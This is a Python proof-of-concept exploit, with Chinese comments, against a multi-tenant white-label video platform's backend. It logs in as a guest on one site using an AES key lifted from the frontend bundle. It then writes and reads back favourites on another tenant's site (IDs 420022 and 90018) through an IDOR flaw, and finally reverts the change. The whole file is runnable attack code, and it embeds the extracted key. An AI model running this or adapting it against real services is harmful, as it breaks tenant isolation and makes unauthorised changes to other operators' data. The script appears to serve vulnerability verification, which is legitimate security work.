#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
白标 H5 多租户后端收藏接口跨租户写入（IDOR / 租户隔离缺失）
  症结：/p/api/v1/video/fav 只认 body 的 siteId，JWT 里只有 accountId，不校验 JWT 与 siteId 是否匹配
  效果：A 站（420022）的免费游客 token 可对 B 站（90018）写收藏并持久化，且可立即回读

前置：x-yes-2 协议 + AES-128-ECB 请求体（key 硬编码在前端 bundle，换站要重新取）
      body = base64(AES-128-ECB(JSON, PKCS#7))，JSON 必含 siteId/deviceId/毫秒 time
      令牌放 sessionId 头；H5 UA + Referer

用法：
  python3 video_fav_cross_tenant.py --base https://<api域名> --own-site 420022 --other-site 90018 --vid 11094388
依赖：pip install pycryptodome requests
"""
import argparse
import base64
import json
import secrets
import sys
import time

import requests
from Crypto.Cipher import AES

KEY = b"RZM15kr$Oh=IxG#o"   # 前端 bundle 硬编码；换站需重新提取
BLOCK = 16
UA = ("Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 "
      "(KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1")


def _pad(raw: bytes) -> bytes:
    n = BLOCK - len(raw) % BLOCK
    return raw + bytes([n]) * n


def _unpad(raw: bytes) -> bytes:
    return raw[:-raw[-1]]


def enc(obj) -> str:
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return base64.b64encode(AES.new(KEY, AES.MODE_ECB).encrypt(_pad(raw))).decode()


def dec(b64: str):
    raw = _unpad(AES.new(KEY, AES.MODE_ECB).decrypt(base64.b64decode(b64)))
    return json.loads(raw.decode())


def dec_maybe(v):
    if isinstance(v, str) and v and len(v) % 4 == 0:
        try:
            return dec(v)
        except Exception:
            return v
    return v


def base_body(site_id: int, device_id: str, **kw) -> str:
    d = {"siteId": site_id, "deviceId": device_id, "time": int(time.time() * 1000)}
    d.update(kw)
    return enc(d)


def make_session(base: str) -> requests.Session:
    s = requests.Session()
    s.headers.update({
        "User-Agent": UA,
        "Content-Type": "application/x-yes-2",
        "platform": "web h5",
        "Referer": base.rstrip("/") + "/",
        "Origin": base.rstrip("/"),
    })
    return s


def guest_login(s, base, site_id, device_id) -> str:
    body = base_body(site_id, device_id, official_type=1)
    r = s.post(base.rstrip("/") + "/api/v2/auth/login/guest", data=body, timeout=20)
    print(f"[login] HTTP {r.status_code} {r.text[:200]}")
    j = r.json()
    data = j.get("data")
    if isinstance(data, str):
        data = dec_maybe(data)
    sid = data.get("sessionId") if isinstance(data, dict) else None
    if not sid:
        sys.exit("[!] 未拿到 sessionId：检查 key / 字段名 / siteId")
    return sid


def post(s, base, path, body, sid=None):
    h = {"sessionId": sid} if sid else {}
    r = s.post(base.rstrip("/") + path, data=body, headers=h, timeout=20)
    try:
        j = r.json()
    except Exception:
        print(f"[{path}] HTTP {r.status_code} 非 JSON: {r.text[:200]}")
        return {}
    if isinstance(j.get("data"), str):
        j["data_dec"] = dec_maybe(j["data"])
    print(f"[{path}] HTTP {r.status_code} code={j.get('code')} msg={j.get('msg')} "
          f"data={json.dumps(j.get('data_dec', j.get('data')), ensure_ascii=False)[:400]}")
    return j


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="API 域名，如 https://xxx.example.xyz")
    ap.add_argument("--own-site", type=int, required=True, help="自己 token 所属站点（本例 420022）")
    ap.add_argument("--other-site", type=int, required=True, help="要越权写入的外站 siteId（本例 90018）")
    ap.add_argument("--vid", required=True, help="外站视频 id")
    ap.add_argument("--device-id", default=secrets.token_hex(16))
    a = ap.parse_args()

    s = make_session(a.base)
    sid = guest_login(s, a.base, a.own_site, a.device_id)

    print("[1] 跨租户写入 fav=true")
    j1 = post(s, a.base, "/p/api/v1/video/fav",
              base_body(a.other_site, a.device_id, id=a.vid, fav=True), sid)

    print("[2] 回读外站收藏列表（必须先回读到，才判成立）")
    j2 = post(s, a.base, "/p/api/v1/video/list/fav",
              base_body(a.other_site, a.device_id), sid)
    data = j2.get("data_dec", j2.get("data"))
    hit = False
    if isinstance(data, list):
        hit = any(str(x.get("id")) == str(a.vid) for x in data if isinstance(x, dict))
    print("[+] 回读命中:", hit, "| fav 返回 code:", j1.get("code"))

    print("[3] 撤销 fav=false")
    post(s, a.base, "/p/api/v1/video/fav",
         base_body(a.other_site, a.device_id, id=a.vid, fav=False), sid)

    print("[4] 对照：同一 token 取外站 user/info（预期 1040400 账户已失效 = JWT 未绑站点）")
    post(s, a.base, "/p/api/v1/user/info", base_body(a.other_site, a.device_id), sid)

    print("\n结论:", "跨租户收藏写入成立" if hit and j1.get("code") == 0 else "未成立，按 usage 排查")


if __name__ == "__main__":
    main()